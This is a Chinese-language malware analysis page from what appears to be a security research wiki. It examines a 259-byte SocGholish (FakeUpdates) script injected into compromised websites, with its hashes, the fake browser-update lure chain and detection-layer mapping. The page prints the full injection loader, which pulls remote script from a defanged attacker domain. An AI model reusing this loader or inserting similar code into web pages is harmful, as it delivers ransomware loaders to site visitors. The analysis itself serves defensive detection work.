---
type: sample-analysis
title: "Web 2026-03 SocGholish（FakeUpdates）被黑站点注入载荷（259 字节 OS:Win 标识 + var qwzx=true 动态拉取 dedicatedservicesusa[.]com 假浏览器更新实样）"
track: "高危权限诱导"
platform: "Web"
family: "SocGholish-FakeUpdates-JS"
sha256: "b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035"
sample_date: "2026-03-02"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b151cd35a8aa986b/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.zip"
parent_page: "[事件] SocGholish FakeUpdates挂马假浏览器更新遭终局行动清理近1.5万站点.md"
attack_surface: ["Web-CompromisedSite-FakeBrowserUpdate", "Ransomware-Initial-Access-Loader"]
coercion_mechanisms: ["fake-chrome-edge-browser-urgent-update-overlay-lure"]
evasion_techniques: ["259byte-minimal-async-script-tag-injection", "base64-encoded-victim-tracking-url-path"]
solvable_layers: ["SG", "page-tagger", "HSDR", "3B-Agent"]
---

# Web 2026-03 SocGholish（FakeUpdates）被黑站点注入载荷（259 字节 OS:Win 标识 + var qwzx=true 动态拉取 dedicatedservicesusa[.]com 假浏览器更新实样）

> 归属主线：`高危权限诱导` | 平台：`Web` | 家族：`SocGholish-FakeUpdates-JS` | 关联事件页：[[[事件] SocGholish FakeUpdates挂马假浏览器更新遭终局行动清理近1.5万站点]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035` |
| **归档 SHA-256（MalwareBazaar）** | `b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035` |
| **原始样本名 / 格式 / 体积** | `b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js` / `js` / `259` bytes |
| **捕获时间 / 家族标签** | `2026-03-02` / `SocGholish` |
| **本地解压样本路径（永久留存）** | [b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b151cd35a8aa986b/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.js) |
| **本地原始加密归档（永久留存）** | [b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b151cd35a8aa986bd6bd6f2148fd9ca37e2953e823d658c088923b49e87b4035.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-03-02 实时捕获的全球最大规模勒索前哨挂马集群 **`SocGholish`（TA569 / FakeUpdates）** 2026 春季活跃变体（仅 259 字节）。与第 45 波 `var ndsx=true` 变种对照可见，攻击者已将防重复加载标志位轮换为 **`var qwzx=true`**，动态向被黑合法站点 DOM 插入异步 `<script>` 标签指向 **`hxxps://clients[.]dedicatedservicesusa[.]com/49U5SZj3WiCH9wN71uUVa5H3A2uAsFEwjaZdJo64SzvBqA==`**，按浏览器 UA 与 Windows 环境实时渲染全屏高仿 Chrome/Edge 紧急更新页，诱骗下载并运行恶意 `.js`/`.zip` 加载器接入勒索软件团伙。

### 实测字节级取证证据
- 完整 259 字节注入脚本实证：`var qwzx=true;;(function(w,a,o,b,t){b=w.createElement(a);t=w.getElementsByTagName(a)[0];b.async=1;b.src=o;t.parentNode.insertBefore(b,t);})(document,'script','hxxps://clients[.]dedicatedservicesusa[.]com/49U5SZj3WiCH9wN71uUVa5H3A2uAsFEwjaZdJo64SzvBqA==');`。

## 3. 端到端诱骗与执行链条

正常浏览被入侵合法企业网站 -> 触发 `SocGholish` 动态注入脚本 -> 覆盖弹出高仿浏览器紧急更新提示 -> 诱导下载运行更新 `.js` 植入初始访问后门。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, page-tagger, HSDR, 3B-Agent`
- **分层检出与防御落地**：`page-tagger` 识别非官方浏览器站点动态弹出“Chrome/Edge 紧急更新下载 `.js`/`.zip`”高危诱骗 UI；`SG` 与 `HSDR` 阻断由浏览器下载目录双击运行的 WSH `.js` 派生 PowerShell。
